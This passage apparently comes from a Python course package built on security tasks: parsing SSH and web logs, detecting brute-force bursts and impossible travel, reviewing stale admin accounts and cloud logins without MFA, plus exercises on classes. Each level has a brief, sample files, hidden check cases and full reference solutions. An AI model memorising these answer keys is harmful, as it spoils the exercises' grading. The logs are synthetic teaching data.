```

```file access.log case=moved
10.0.0.5 / 301
10.0.0.5 /200 404
10.0.0.5 /new 200
10.0.0.5 /500 302
```

## starter

```python starter
families = {}

with open("access.log") as f:
    for line in f:
        address, path, status = line.split()

# Print each family in order.
```

## solution

```python solution
families = {}

with open("access.log") as f:
    for line in f:
        address, path, status = line.split()
        family = status[0]
        families[family] = families.get(family, 0) + 1

for family in sorted(families):
    print(f"{family}xx: {families[family]}")
```

## hints

- `status` is text, so `status[0]` is its first digit.
- Count with `families[family] = families.get(family, 0) + 1`.

## debrief

A jump in `4xx` often means somebody is guessing at pages. A jump in `5xx` means something is breaking, and it may be the same person.

## check

- case main: An ordinary hour
- case moved: Redirects, and numbers in the paths

@@@ level py-08
title: Who knocked?
act: 3
concepts: re module, sets, sorted() with a key, ipaddress
read: python-regex, python-ipaddress

## brief

Pull every **source IP** out of the failed-password lines, without repeats, and print them in numeric order, followed by a count:

```text
192.0.2.44
198.51.100.23
203.0.113.9
3 unique sources
```

Careful with the order: as text, `"10.0.0.10"` sorts before `"10.0.0.9"`, which is wrong for addresses. The `ipaddress` module sorts them properly.

## files

```file auth.log
Mar 14 02:10:41 web01 sshd[2190]: Accepted publickey for deploy from 10.0.4.12 port 50110 ssh2
Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2
Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 203.0.113.9 port 52150 ssh2
Mar 14 02:14:02 web01 sshd[2210]: Failed password for invalid user admin from 198.51.100.23 port 40022 ssh2
Mar 14 02:16:44 web01 sshd[2240]: Failed password for deploy from 192.0.2.44 port 1022 ssh2
Mar 14 02:17:30 web01 sshd[2250]: Accepted password for deploy from 192.0.2.44 port 1030 ssh2
```

```file auth.log case=internal
Mar 15 01:00:00 db02 sshd[100]: Failed password for root from 10.0.0.10 port 5000 ssh2
Mar 15 01:00:01 db02 sshd[101]: Failed password for root from 10.0.0.9 port 5001 ssh2
Mar 15 01:00:02 db02 sshd[102]: Failed password for root from 10.0.0.10 port 5002 ssh2
Mar 15 01:00:03 db02 sshd[103]: Failed password for invalid user test from 9.9.9.9 port 5003 ssh2
Mar 15 01:00:04 db02 sshd[104]: Failed password for root from 10.0.0.100 port 5004 ssh2
```

## starter

```python starter
import re
import ipaddress

PATTERN = re.compile(r"Failed password for .* from (\S+) port")

sources = set()
with open("auth.log") as log:
    for line in log:
        match = PATTERN.search(line)
        # When the line matches, add the captured IP to sources.

# Print the IPs in numeric order, then the count.
```

## solution

```python solution
import re
import ipaddress

PATTERN = re.compile(r"Failed password for .* from (\S+) port")

sources = set()
with open("auth.log") as log:
    for line in log:
        match = PATTERN.search(line)
        if match:
            sources.add(match.group(1))

for ip in sorted(sources, key=ipaddress.ip_address):
    print(ip)
print(f"{len(sources)} unique sources")
```

## hints

- `match.group(1)` is the text captured by the first `( )` in the pattern.
- A `set` ignores repeats for you: `sources.add(ip)`.
- `sorted(sources, key=ipaddress.ip_address)` sorts by the address's numeric value.

## debrief

Sorting IPs as text is a small bug that produces confusing reports. `ipaddress` also knows which ranges are private, loopback or reserved, which you will use later when triaging sources.

## check

- case main: The sample log
- case internal: Addresses that sort badly as text

@@@ level py-09
title: Brute force
act: 3
concepts: collections.Counter, most_common(), thresholds
read: python-collections, python-regex

## brief

One failed login is a typo. Dozens from the same address is an attack. Count failed passwords **per source IP** and report every IP with at least `THRESHOLD` failures, highest count first (ties in IP order):

```text
203.0.113.9 attempts=6
198.51.100.23 attempts=5
```

If no source reaches the threshold, print `No brute force detected`.

## files

```file auth.log
Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2
Mar 14 02:13:07 web01 sshd[2202]: Failed password for root from 203.0.113.9 port 52146 ssh2
Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 203.0.113.9 port 52150 ssh2
Mar 14 02:13:12 web01 sshd[2205]: Failed password for root from 203.0.113.9 port 52162 ssh2
Mar 14 02:13:15 web01 sshd[2206]: Failed password for root from 203.0.113.9 port 52164 ssh2
Mar 14 02:13:19 web01 sshd[2207]: Failed password for root from 203.0.113.9 port 52168 ssh2
Mar 14 02:14:02 web01 sshd[2210]: Failed password for invalid user admin from 198.51.100.23 port 40022 ssh2
Mar 14 02:14:05 web01 sshd[2212]: Failed password for invalid user admin from 198.51.100.23 port 40031 ssh2
Mar 14 02:14:09 web01 sshd[2213]: Failed password for invalid user guest from 198.51.100.23 port 40035 ssh2
Mar 14 02:14:11 web01 sshd[2214]: Failed password for invalid user test from 198.51.100.23 port 40039 ssh2
Mar 14 02:14:15 web01 sshd[2215]: Failed password for invalid user user from 198.51.100.23 port 40042 ssh2
Mar 14 02:16:44 web01 sshd[2240]: Failed password for deploy from 192.0.2.44 port 1022 ssh2
Mar 14 02:17:30 web01 sshd[2250]: Accepted password for deploy from 192.0.2.44 port 1030 ssh2
```

```file auth.log case=calm
Mar 15 09:00:00 web01 sshd[100]: Failed password for ana from 10.0.4.20 port 6000 ssh2
Mar 15 09:00:30 web01 sshd[101]: Accepted password for ana from 10.0.4.20 port 6001 ssh2
Mar 15 11:12:00 web01 sshd[140]: Failed password for raj from 10.0.4.31 port 6100 ssh2
```

```file auth.log case=tie
Mar 16 03:00:01 web01 sshd[1]: Failed password for root from 203.0.113.80 port 1 ssh2
Mar 16 03:00:02 web01 sshd[2]: Failed password for root from 198.51.100.7 port 2 ssh2
Mar 16 03:00:03 web01 sshd[3]: Failed password for root from 203.0.113.80 port 3 ssh2
Mar 16 03:00:04 web01 sshd[4]: Failed password for root from 198.51.100.7 port 4 ssh2
Mar 16 03:00:05 web01 sshd[5]: Failed password for root from 203.0.113.80 port 5 ssh2
Mar 16 03:00:06 web01 sshd[6]: Failed password for root from 198.51.100.7 port 6 ssh2
Mar 16 03:00:07 web01 sshd[7]: Failed password for root from 203.0.113.80 port 7 ssh2
Mar 16 03:00:08 web01 sshd[8]: Failed password for root from 198.51.100.7 port 8 ssh2
Mar 16 03:00:09 web01 sshd[9]: Failed password for root from 203.0.113.80 port 9 ssh2
Mar 16 03:00:10 web01 sshd[10]: Failed password for root from 198.51.100.7 port 10 ssh2
Mar 16 03:00:11 web01 sshd[11]: Failed password for root from 192.0.2.1 port 11 ssh2
```

## starter

```python starter
import re
from collections import Counter

THRESHOLD = 5
PATTERN = re.compile(r"Failed password for .* from (\S+) port")

failures = Counter()
with open("auth.log") as log:
    for line in log:
        match = PATTERN.search(line)
        if match:
            failures[match.group(1)] += 1

# Report each IP with at least THRESHOLD failures, highest first.
```

## solution

```python solution
import re
import ipaddress
from collections import Counter

THRESHOLD = 5
PATTERN = re.compile(r"Failed password for .* from (\S+) port")

failures = Counter()
with open("auth.log") as log:
    for line in log:
        match = PATTERN.search(line)
        if match:
            failures[match.group(1)] += 1

noisy = [(ip, n) for ip, n in failures.items() if n >= THRESHOLD]
noisy.sort(key=lambda item: (-item[1], ipaddress.ip_address(item[0])))

if not noisy:
    print("No brute force detected")
for ip, n in noisy:
    print(f"{ip} attempts={n}")
```

## hints

- A `Counter` works like a dictionary whose missing keys start at `0`.
- Build a list of `(ip, count)` pairs that pass the threshold, then sort it.
- Sort with `key=lambda item: (-item[1], ipaddress.ip_address(item[0]))` for "highest count, then IP order".
- An empty list is falsy, so `if not noisy:` catches the quiet case.

## debrief

Fixed thresholds are the simplest detection rule and the easiest to evade: an attacker who tries four passwords an hour never trips "five failures". The next levels add a time window, which is how real detections such as fail2ban work.

## check

- case main: The sample log
- case calm: Nobody over the threshold
- case tie: Two attackers with the same count

@@@ level py-79
title: Put it in writing
act: 3
concepts: open() with "w", writing files
read: python-files

## brief

Read `alerts.txt`, and write the ones marked `high` to a new file called `urgent.txt`. Give each a number and leave out the word `high`:

```text
1. web01 new admin account
2. db02 large download
```

Then print how many you wrote: `2 urgent alerts`.

If there are none, `urgent.txt` should still be made, and be empty.

## files

```file alerts.txt
low web01 disk nearly full
high web01 new admin account
medium mail01 slow
high db02 large download
```

```file alerts.txt case=quiet
low web01 high disk use
```

## starter

```python starter
urgent = []

with open("alerts.txt") as f:
    for line in f:
        level, text = line.strip().split(" ", 1)

print(f"{len(urgent)} urgent alerts")
```

## solution

```python solution
urgent = []

with open("alerts.txt") as f:
    for line in f:
        level, text = line.strip().split(" ", 1)
        if level == "high":
            urgent.append(text)

with open("urgent.txt", "w") as out:
    for number, text in enumerate(urgent, 1):
        out.write(f"{number}. {text}\n")

print(f"{len(urgent)} urgent alerts")
```

## hints

- `open("urgent.txt", "w")` opens a file for writing. It makes the file, or empties it if it is there.
- `out.write()` does not add a new line for you. End each one with `\n`.
- `print(text, file=out)` works too, and does add it.

## debrief

`"w"` wipes whatever was in the file before. To add to the end of a log, open it with `"a"`.

## check

- case main: Two urgent alerts
- case quiet: The word "high" somewhere else
- compare urgent.txt

@@@ level py-10
title: Stale admins
act: 3
concepts: csv.DictReader, datetime.date, timedelta
read: python-csv, python-datetime

## brief

An access review: `users.csv` lists every account. For each **admin**, flag two problems:

- `stale (N days)`: the last login was more than 90 days before today
- `no MFA`: the `mfa` column says `no`

Today is fixed at **14 March 2025** (`TODAY` in the starter). Print one line per admin with a problem, in file order, with the problems joined by `, `:

```text
mbrooks: stale (174 days)
svc_backup: stale (365 days), no MFA
```

If every admin is fine, print `All admin accounts look healthy`.

## files

```file users.csv
username,role,last_login,mfa
ana,analyst,2025-03-13,yes
mbrooks,admin,2024-09-21,yes
jlee,admin,2025-03-01,yes
svc_backup,admin,2024-03-14,no
raj,analyst,2024-01-02,no
okafor,admin,2025-02-10,yes
```

```file users.csv case=healthy
username,role,last_login,mfa
ana,analyst,2024-01-01,no
jlee,admin,2025-03-01,yes
okafor,admin,2024-12-14,yes
```

```file users.csv case=edge
username,role,last_login,mfa
exactly90,admin,2024-12-14,yes
day91,admin,2024-12-13,yes
nomfa,admin,2025-03-14,no
```

## starter

```python starter
import csv
from datetime import date

TODAY = date(2025, 3, 14)

with open("users.csv", newline="") as f:
    for row in csv.DictReader(f):
        # row is a dictionary: row["username"], row["role"], ...
        pass
```

## solution

```python solution
import csv
from datetime import date

TODAY = date(2025, 3, 14)

found = False
with open("users.csv", newline="") as f:
    for row in csv.DictReader(f):
        if row["role"] != "admin":
            continue
        problems = []
        age = (TODAY - date.fromisoformat(row["last_login"])).days
        if age > 90:
            problems.append(f"stale ({age} days)")
        if row["mfa"] == "no":
            problems.append("no MFA")
        if problems:
            found = True
            print(f"{row['username']}: {', '.join(problems)}")

if not found:
    print("All admin accounts look healthy")
```

## hints

- `date.fromisoformat("2024-09-21")` turns the text into a date.
- Subtracting two dates gives a `timedelta`; its `.days` is a whole number.
- "More than 90 days" means `> 90`: an account last seen exactly 90 days ago is not stale yet.
- Collect the problems in a list and print `", ".join(problems)`.

## debrief

Dormant admin accounts and admins without MFA are two of the findings that turn up in almost every access review, because both are what an attacker with a phished or leaked password is looking for.

## check

- case main: The sample export
- case healthy: Nothing to flag
- case edge: Exactly on the 90-day line

@@@ level py-11
title: Console logins
act: 3
concepts: json, nested dictionaries, dict.get()
read: python-json

## brief

`events.json` is an export of cloud audit events. Find **successful console logins made without MFA** and print one line each, in file order:

```text
ana logged in without MFA from 198.51.100.4 at 2025-03-13T22:14:05Z
```

A login counts when `eventName` is `ConsoleLogin`, `responseElements.ConsoleLogin` is `Success` and `additionalEventData.MFAUsed` is `No`. Not every event has every field, so a missing field must not crash the script. Finish with a count: `1 risky login(s)`.

## files

```file events.json
[
  {"eventTime": "2025-03-13T21:02:11Z", "eventName": "ConsoleLogin", "userIdentity": {"userName": "jlee"}, "sourceIPAddress": "10.0.4.20", "additionalEventData": {"MFAUsed": "Yes"}, "responseElements": {"ConsoleLogin": "Success"}},
  {"eventTime": "2025-03-13T22:13:40Z", "eventName": "ConsoleLogin", "userIdentity": {"userName": "ana"}, "sourceIPAddress": "198.51.100.4", "additionalEventData": {"MFAUsed": "No"}, "responseElements": {"ConsoleLogin": "Failure"}},
  {"eventTime": "2025-03-13T22:14:05Z", "eventName": "ConsoleLogin", "userIdentity": {"userName": "ana"}, "sourceIPAddress": "198.51.100.4", "additionalEventData": {"MFAUsed": "No"}, "responseElements": {"ConsoleLogin": "Success"}},
  {"eventTime": "2025-03-13T22:15:30Z", "eventName": "CreateAccessKey", "userIdentity": {"userName": "ana"}, "sourceIPAddress": "198.51.100.4", "responseElements": {"accessKey": {"userName": "ana"}}},
  {"eventTime": "2025-03-13T22:20:00Z", "eventName": "GetObject", "userIdentity": {"userName": "svc_reports"}, "sourceIPAddress": "10.0.9.3"}
]
```

```file events.json case=sparse
[
  {"eventTime": "2025-03-14T01:00:00Z", "eventName": "ConsoleLogin", "userIdentity": {"userName": "root"}, "sourceIPAddress": "203.0.113.66", "additionalEventData": {"MFAUsed": "No"}, "responseElements": {"ConsoleLogin": "Success"}},
  {"eventTime": "2025-03-14T01:05:00Z", "eventName": "ConsoleLogin", "userIdentity": {"userName": "raj"}, "sourceIPAddress": "10.0.4.31", "responseElements": {"ConsoleLogin": "Success"}},
  {"eventTime": "2025-03-14T01:06:00Z", "eventName": "ConsoleLogin", "userIdentity": {"userName": "kim"}, "sourceIPAddress": "203.0.113.67", "additionalEventData": {"MFAUsed": "No"}},
  {"eventTime": "2025-03-14T01:07:00Z", "eventName": "ConsoleLogin", "userIdentity": {"userName": "lee"}, "sourceIPAddress": "203.0.113.68", "additionalEventData": {"MFAUsed": "No"}, "responseElements": {"ConsoleLogin": "Success"}}
]
```

## starter

```python starter
import json

with open("events.json") as f:
    events = json.load(f)

for event in events:
    # event is a dictionary. Look up the fields with event.get(...)
    pass
```

## solution

```python solution
import json

with open("events.json") as f:
    events = json.load(f)

risky = 0
for event in events:
    if event.get("eventName") != "ConsoleLogin":
        continue
    result = event.get("responseElements", {}).get("ConsoleLogin")
    mfa = event.get("additionalEventData", {}).get("MFAUsed")
    if result == "Success" and mfa == "No":
        user = event["userIdentity"]["userName"]
        print(f"{user} logged in without MFA from {event['sourceIPAddress']} at {event['eventTime']}")
        risky += 1

print(f"{risky} risky login(s)")
```

## hints

- `json.load(f)` turns the file into Python lists and dictionaries.
- `event["key"]` raises `KeyError` when the key is missing; `event.get("key", {})` returns `{}` instead, and you can chain another `.get()` on it.
- Check all three conditions before printing.

## debrief

A successful console login without MFA, followed minutes later by `CreateAccessKey`, is a textbook cloud account takeover: the attacker makes themselves a long-lived key before the password is reset.

## check

- case main: The sample export
- case sparse: Events with missing fields

@@@ level py-80
title: The missing pages
act: 3
concepts: gaps in a sequence, ranges
read: python-files, python-loops

## brief

Every record in `audit.log` has a number, and the numbers go up by one. If some are missing, somebody may have deleted them.

Print each gap. Use a dash when more than one record is gone, and finish with the total:

```text
missing 104
missing 108-110
4 records missing
```

If nothing is missing, print only `0 records missing`.

## files

```file audit.log
102 logon ana
103 logon ben
105 logoff ana
106 logon cat
107 new-user svc2
111 logoff cat
```

```file audit.log case=whole
7 start
8 logon ana
9 logoff ana
```

```file audit.log case=long
998 logon ana
1002 logon ana
1003 logon ben
1005 logon cat
```

## starter

```python starter
previous = None
missing = 0

with open("audit.log") as f:
    for line in f:
        number = int(line.split()[0])
        # Compare number with previous, then remember it.

print(f"{missing} records missing")
```

## solution

```python solution
previous = None
missing = 0

with open("audit.log") as f:
    for line in f:
        number = int(line.split()[0])
        if previous is not None and number > previous + 1:
            first, last = previous + 1, number - 1
            missing += last - first + 1
            print(f"missing {first}" if first == last else f"missing {first}-{last}")
        previous = number

print(f"{missing} records missing")
```

## hints

- There is a gap when `number` is more than `previous + 1`.
- The gap runs from `previous + 1` to `number - 1`.
- The first line has nothing before it, so check that `previous` is not `None`.
- Set `previous = number` at the end of every turn.

## debrief

Attackers who clean up after themselves usually delete the lines that mention them. They rarely remember the numbers. A gap does not say what happened, but it does say when to look.

## check

- case main: Two gaps
- case whole: Nothing missing
- case long: Gaps across a thousand

@@@ level py-12
title: Burst
act: 3
concepts: datetime.strptime(), timedelta, sliding windows
read: python-datetime

## brief

A fixed threshold misses slow attacks and over-reports long, quiet ones. Real tools look for a **burst**: at least 5 failures from one IP within **60 seconds**.

For each IP with a burst, print the time of the first failure in its first burst, in IP order:

```text
198.51.100.23 burst at 02:14:02
```

If there are none, print `No bursts`. Timestamps look like `Mar 14 02:14:02`; parse them with `datetime.strptime(text, "%b %d %H:%M:%S")`.

## files

```file auth.log
Mar 14 01:00:00 web01 sshd[2101]: Failed password for root from 203.0.113.9 port 50001 ssh2
Mar 14 01:20:00 web01 sshd[2102]: Failed password for root from 203.0.113.9 port 50002 ssh2
Mar 14 01:40:00 web01 sshd[2103]: Failed password for root from 203.0.113.9 port 50003 ssh2
Mar 14 02:00:00 web01 sshd[2104]: Failed password for root from 203.0.113.9 port 50004 ssh2
Mar 14 02:13:00 web01 sshd[2105]: Failed password for root from 203.0.113.9 port 50005 ssh2
Mar 14 02:14:02 web01 sshd[2210]: Failed password for invalid user admin from 198.51.100.23 port 40022 ssh2
Mar 14 02:14:05 web01 sshd[2212]: Failed password for invalid user admin from 198.51.100.23 port 40031 ssh2
Mar 14 02:14:09 web01 sshd[2213]: Failed password for invalid user guest from 198.51.100.23 port 40035 ssh2
Mar 14 02:14:41 web01 sshd[2214]: Failed password for invalid user test from 198.51.100.23 port 40039 ssh2
Mar 14 02:15:01 web01 sshd[2215]: Failed password for invalid user user from 198.51.100.23 port 40042 ssh2
Mar 14 02:16:44 web01 sshd[2240]: Failed password for deploy from 192.0.2.44 port 1022 ssh2
```

```file auth.log case=edges
Mar 15 03:00:00 web01 sshd[1]: Failed password for root from 192.0.2.7 port 1 ssh2
Mar 15 03:00:10 web01 sshd[2]: Failed password for root from 192.0.2.7 port 2 ssh2
Mar 15 03:00:20 web01 sshd[3]: Failed password for root from 192.0.2.7 port 3 ssh2
Mar 15 03:00:30 web01 sshd[4]: Failed password for root from 192.0.2.7 port 4 ssh2
Mar 15 03:01:01 web01 sshd[5]: Failed password for root from 192.0.2.7 port 5 ssh2
Mar 15 03:01:05 web01 sshd[6]: Failed password for root from 192.0.2.7 port 6 ssh2
Mar 15 04:00:00 web01 sshd[7]: Failed password for root from 10.0.0.5 port 7 ssh2
Mar 15 04:00:15 web01 sshd[8]: Failed password for root from 10.0.0.5 port 8 ssh2
Mar 15 04:00:30 web01 sshd[9]: Failed password for root from 10.0.0.5 port 9 ssh2
Mar 15 04:00:45 web01 sshd[10]: Failed password for root from 10.0.0.5 port 10 ssh2
Mar 15 04:01:00 web01 sshd[11]: Failed password for root from 10.0.0.5 port 11 ssh2
```

```file auth.log case=slow
Mar 16 05:00:00 web01 sshd[1]: Failed password for root from 203.0.113.80 port 1 ssh2
Mar 16 05:01:00 web01 sshd[2]: Failed password for root from 203.0.113.80 port 2 ssh2
Mar 16 05:02:00 web01 sshd[3]: Failed password for root from 203.0.113.80 port 3 ssh2
Mar 16 05:03:00 web01 sshd[4]: Failed password for root from 203.0.113.80 port 4 ssh2
Mar 16 05:04:00 web01 sshd[5]: Failed password for root from 203.0.113.80 port 5 ssh2
```

## starter

```python starter
import re
import ipaddress
from collections import defaultdict
from datetime import datetime, timedelta

PATTERN = re.compile(r"^(\w{3} +\d+ [\d:]{8}) .*Failed password for .* from (\S+) port")
WINDOW = timedelta(seconds=60)
BURST = 5

times = defaultdict(list)
with open("auth.log") as log:
    for line in log:
        match = PATTERN.search(line)
        if match:
            when = datetime.strptime(match.group(1), "%b %d %H:%M:%S")
            times[match.group(2)].append(when)

# For each IP, look for BURST failures that fit inside WINDOW.
```

## solution

```python solution
import re
import ipaddress
from collections import defaultdict
from datetime import datetime, timedelta

PATTERN = re.compile(r"^(\w{3} +\d+ [\d:]{8}) .*Failed password for .* from (\S+) port")
WINDOW = timedelta(seconds=60)
BURST = 5

times = defaultdict(list)
with open("auth.log") as log:
    for line in log:
        match = PATTERN.search(line)
        if match:
            when = datetime.strptime(match.group(1), "%b %d %H:%M:%S")
            times[match.group(2)].append(when)

found = False
for ip in sorted(times, key=ipaddress.ip_address):
    stamps = sorted(times[ip])
    for i in range(len(stamps) - BURST + 1):
        if stamps[i + BURST - 1] - stamps[i] <= WINDOW:
            print(f"{ip} burst at {stamps[i].strftime('%H:%M:%S')}")
            found = True
            break

if not found:
    print("No bursts")
```

## hints

- For one IP, sort its timestamps. A burst exists if, for some `i`, the failure at `i + 4` is at most 60 seconds after the failure at `i`.
- `range(len(stamps) - BURST + 1)` gives every starting position that has four more failures after it.
- Subtracting two datetimes gives a `timedelta` you can compare with `WINDOW`.
- Exactly 60 seconds apart still counts (`<=`). Print each IP once, at its first burst, then `break`.

## debrief

This "N events in T seconds" pattern is the core of rate-based detection everywhere: SSH, web logins, password sprays, API abuse. Note what it misses too: five attempts a minute apart look like a slow, patient attacker, and the third hidden case is exactly that.

## check

- case main: The sample log
- case edges: Exactly 60 seconds, and a near miss
- case slow: A slow, patient attacker

@@@ level py-81
title: Faster than a plane
act: 3
concepts: datetime, comparing neighbours, dictionaries
read: python-datetime

## brief

If somebody logs in from Leeds and then from Lima 20 minutes later, at least one of them is not who they say.

Each line of `logins.txt` is `date time user city`, in time order. Print a line whenever a user logs in from a **different city less than 2 hours** after their last login:

```text
ana: Leeds -> Lima in 20 minutes
```

Compare each login with the same user's previous one.

## files

```file logins.txt
2025-03-14 08:00 ana Leeds
2025-03-14 08:05 ben York
2025-03-14 08:20 ana Lima
2025-03-14 09:00 ben York
2025-03-14 13:00 ben Leeds
```

```file logins.txt case=edges
2025-03-13 23:50 cat Oslo
2025-03-14 00:30 cat Cairo
2025-03-14 02:30 cat Oslo
2025-03-14 04:29 cat Cairo
```

## starter

```python starter
from datetime import datetime

last = {}

with open("logins.txt") as f:
    for line in f:
        date, time, user, city = line.split()
        when = datetime.strptime(f"{date} {time}", "%Y-%m-%d %H:%M")
```

## solution

```python solution
from datetime import datetime

last = {}

with open("logins.txt") as f:
    for line in f:
        date, time, user, city = line.split()
        when = datetime.strptime(f"{date} {time}", "%Y-%m-%d %H:%M")
        if user in last:
            before, old_city = last[user]
            minutes = int((when - before).total_seconds() // 60)
            if city != old_city and minutes < 120:
                print(f"{user}: {old_city} -> {city} in {minutes} minutes")
        last[user] = (when, city)
```

## hints

- Keep the last time and city for each user as a pair: `last[user] = (when, city)`.
- Taking one `datetime` from another gives a length of time. `.total_seconds() // 60` turns it into minutes.
- Update `last` on every login, not only the odd ones.

## debrief

Analysts call this **impossible travel**. VPNs set it off all day long, because they make people appear to be somewhere else. A good rule knows the company's own VPN addresses.

## check

- case main: Leeds to Lima
- case edges: Midnight, and exactly two hours

@@@ level py-35
title: Your first class
act: 4
concepts: class, __init__, self, methods
read: python-classes

## brief

A class bundles data with the functions that work on it. Write a class `Host`:

- `Host(name)` sets `name`, an empty list `ports` and `risk` at `0`
- `open_port(port)` adds a port once (opening it again changes nothing) and adds 10 to `risk`, or 40 for ports 23 and 3389
- `summary()` returns text like `web01: 2 ports, risk 50`

## starter

```python starter
class Host:
    def __init__(self, name):
        self.name = name

    def open_port(self, port):
        pass

    def summary(self):
        return self.name
```

## solution

```python solution
class Host:
    RISKY = {23, 3389}

    def __init__(self, name):
        self.name = name
        self.ports = []
        self.risk = 0

    def open_port(self, port):
        if port in self.ports:
            return
        self.ports.append(port)
        self.risk += 40 if port in self.RISKY else 10

    def summary(self):
        return f"{self.name}: {len(self.ports)} ports, risk {self.risk}"
```

```python tail
_web = Host("web01")
_old = Host("old01")
_web.open_port(80)
_web.open_port(23)
_web.open_port(80)
print(_web.summary())
print(_web.ports, _web.risk)
print(_old.summary())
_old.open_port(3389)
print(_old.summary(), "|", _web.summary())
```

## hints

- `__init__` runs when you write `Host("web01")`. Set the starting values there.
- `self` is the object the method was called on: `self.ports.append(port)`.
- Create the list inside `__init__`. A list written directly under `class` is shared by every host.
- Leave `open_port` early if the port is already known.

## debrief

Each object keeps its own state, so two hosts never mix their ports. A class earns its place when several functions keep passing the same data around.

## check

- case main: Two hosts that stay separate

@@@ level py-36
title: Guarded values
act: 4
concepts: @property, setters, validation
read: python-classes

## brief

Write a class `Alert` that cannot hold bad data:

- `Alert(title, score)` stores both
- setting `score`, at any time, raises `ValueError("score must be 0 to 100")` if it is outside that range
- `level` is **read-only** and worked out from the score: `"high"` from 70, `"medium"` from 40, otherwise `"low"`

`alert.score` and `alert.level` are used without brackets.

## starter

```python starter
class Alert:
    def __init__(self, title, score):
        self.title = title
        self.score = score
        self.level = "low"
```

## solution

```python solution
class Alert:
    def __init__(self, title, score):
        self.title = title
        self.score = score

    @property
    def score(self):
        return self._score

    @score.setter
    def score(self, value):
        if not 0 <= value <= 100:
            raise ValueError("score must be 0 to 100")
        self._score = value

    @property
    def level(self):
        if self.score >= 70:
            return "high"
        if self.score >= 40:
            return "medium"
        return "low"
```

```python tail
_a = Alert("Odd login", 40)
print(_a.title, _a.score, _a.level)
_a.score = 70
print(_a.score, _a.level)
_a.score = 39
print(_a.level)
for _bad in (-1, 101):
    try:
        _a.score = _bad
        print("accepted", _bad)
    except ValueError as _e:
        print(_e)
try:
    Alert("Broken", 500)
    print("accepted 500")
except ValueError as _e:
    print(_e)
try:
    _a.level = "high"
    print("level was changed")
except AttributeError:
    print("level is read-only")
print(_a.score)
```

## hints

- `@property` above a method lets callers read it without brackets.
- `@score.setter` marks the method that runs on `alert.score = 5`.
- Keep the real value under another name, usually `self._score`. Using `self.score` inside its own setter calls itself for ever.
- A property with no setter is read-only.
- `self.score = score` in `__init__` goes through the setter too.

## debrief

Validate at the edge of the object and the rest of the code can trust it. Working `level` out each time also means it can never disagree with `score`.

## check

- case main: Valid changes, bad values and a read-only level

@@@ level py-37
title: Acts like a list
act: 4
concepts: __len__, __contains__, __iter__, __eq__, __repr__
read: python-classes

## brief

Python calls special "dunder" methods when you use `len()`, `in`, `for` and `==`. Write a class `Watchlist` that supports them:

- `Watchlist(items)` keeps each indicator once, in lower case
- `len(w)`: how many there are
- `x in w`: true whatever the case of `x`
- `for x in w`: alphabetical order
- `w1 == w2`: true when they hold the same indicators
- `w1 + w2`: a new `Watchlist` with both
- `repr(w)`: `Watchlist(3 items)`

## starter

```python starter
class Watchlist:
    def __init__(self, items=()):
        self.items = list(items)

    def __len__(self):
        return len(self.items)
```

## solution

```python solution
class Watchlist:
    def __init__(self, items=()):
        self.items = {item.lower() for item in items}

    def __len__(self):
        return len(self.items)

    def __contains__(self, item):
        return item.lower() in self.items

    def __iter__(self):
        return iter(sorted(self.items))

    def __eq__(self, other):
        return isinstance(other, Watchlist) and self.items == other.items

    def __add__(self, other):
        return Watchlist(self.items | other.items)

    def __repr__(self):
        return f"Watchlist({len(self)} items)"
```

```python tail
_a = Watchlist(["Update.example", "cdn.example", "update.EXAMPLE"])
_b = Watchlist(["mail.example"])
print(len(_a), "CDN.example" in _a, "other.example" in _a)
print(list(_a))
print(_a == Watchlist(["cdn.example", "update.example"]), _a == _b, _a == "text")
_both = _a + _b
print(_both, len(_a), len(_b))
print([x for x in _both])
print(bool(Watchlist()), bool(_a))
```

## hints

- A set already keeps each item once.
- `__contains__(self, item)` is what `item in w` calls.
- `__iter__` can return `iter(sorted(self.items))`.
- `__add__` should build a new `Watchlist` and leave both originals alone.
- Check `isinstance(other, Watchlist)` in `__eq__` before touching `other.items`.

## debrief

With a few dunder methods your class works with `sorted()`, `list()`, `for` and the rest of the language. Objects with a `__len__` of zero are also false in an `if`, which you got for free.

## check

- case main: Every operation

@@@ level py-38
title: Family of rules
act: 4
concepts: inheritance, super(), overriding
read: python-classes

## brief

`Rule` is the parent class and is finished. Write two children:

- `WordRule(name, word)`: matches when `word` appears in the line, ignoring case
- `CountRule(name, word, limit)`: a **child of `WordRule`** that matches once it has seen its word in `limit` lines or more. It must keep count between calls.

Then write `run(rules, lines)`, which returns a list of `(line number, rule name)` for every match. Lines count from 1.

`run` should not know which kind of rule it has.

## starter

```python starter
class Rule:
    def __init__(self, name):
        self.name = name

    def matches(self, line):
        raise NotImplementedError(f"{type(self).__name__} needs matches()")


class WordRule(Rule):
    pass


class CountRule(WordRule):
    pass


def run(rules, lines):
    return []
```

## solution

```python solution
class Rule:
    def __init__(self, name):
        self.name = name

    def matches(self, line):
        raise NotImplementedError(f"{type(self).__name__} needs matches()")


class WordRule(Rule):
    def __init__(self, name, word):
        super().__init__(name)
        self.word = word.lower()

    def matches(self, line):
        return self.word in line.lower()


class CountRule(WordRule):
    def __init__(self, name, word, limit):
        super().__init__(name, word)
        self.limit = limit
        self.seen = 0

    def matches(self, line):
        if not super().matches(line):
            return False
        self.seen += 1
        return self.seen >= self.limit


def run(rules, lines):
    return [(number, rule.name) for number, line in enumerate(lines, 1) for rule in rules if rule.matches(line)]
```

```python tail
_lines = ["Login FAILED ana", "login ok ana", "login failed root", "sudo by ana", "LOGIN failed root"]
_rules = [WordRule("sudo-used", "SUDO"), CountRule("brute-force", "failed", 2)]
for _hit in run(_rules, _lines):
    print(_hit)
print(isinstance(_rules[1], WordRule), issubclass(CountRule, Rule), _rules[1].seen)
try:
    run([Rule("bare")], ["x"])
except NotImplementedError as _e:
    print(_e)
```

## hints

- `super().__init__(name)` runs the parent's set-up, so you do not repeat it.
- `super().matches(line)` reuses the parent's test.
- `CountRule` needs its own counter, created in `__init__`.
- `enumerate(lines, 1)` counts from 1.

## debrief

`run` works with any object that has a `name` and a `matches` method, including rules nobody has written yet. That is polymorphism, and it is how real detection engines take plug-ins.

## check

- case main: Two kinds of rule over five lines

@@@ level py-39
title: Less typing
act: 4
concepts: @dataclass, Enum, field()
read: python-classes

## brief

`@dataclass` writes `__init__`, `__repr__` and `__eq__` for you. `Enum` gives names to a fixed set of values. Build:

- an `Enum` called `Status` with `NEW = 1`, `OPEN = 2`, `CLOSED = 3`
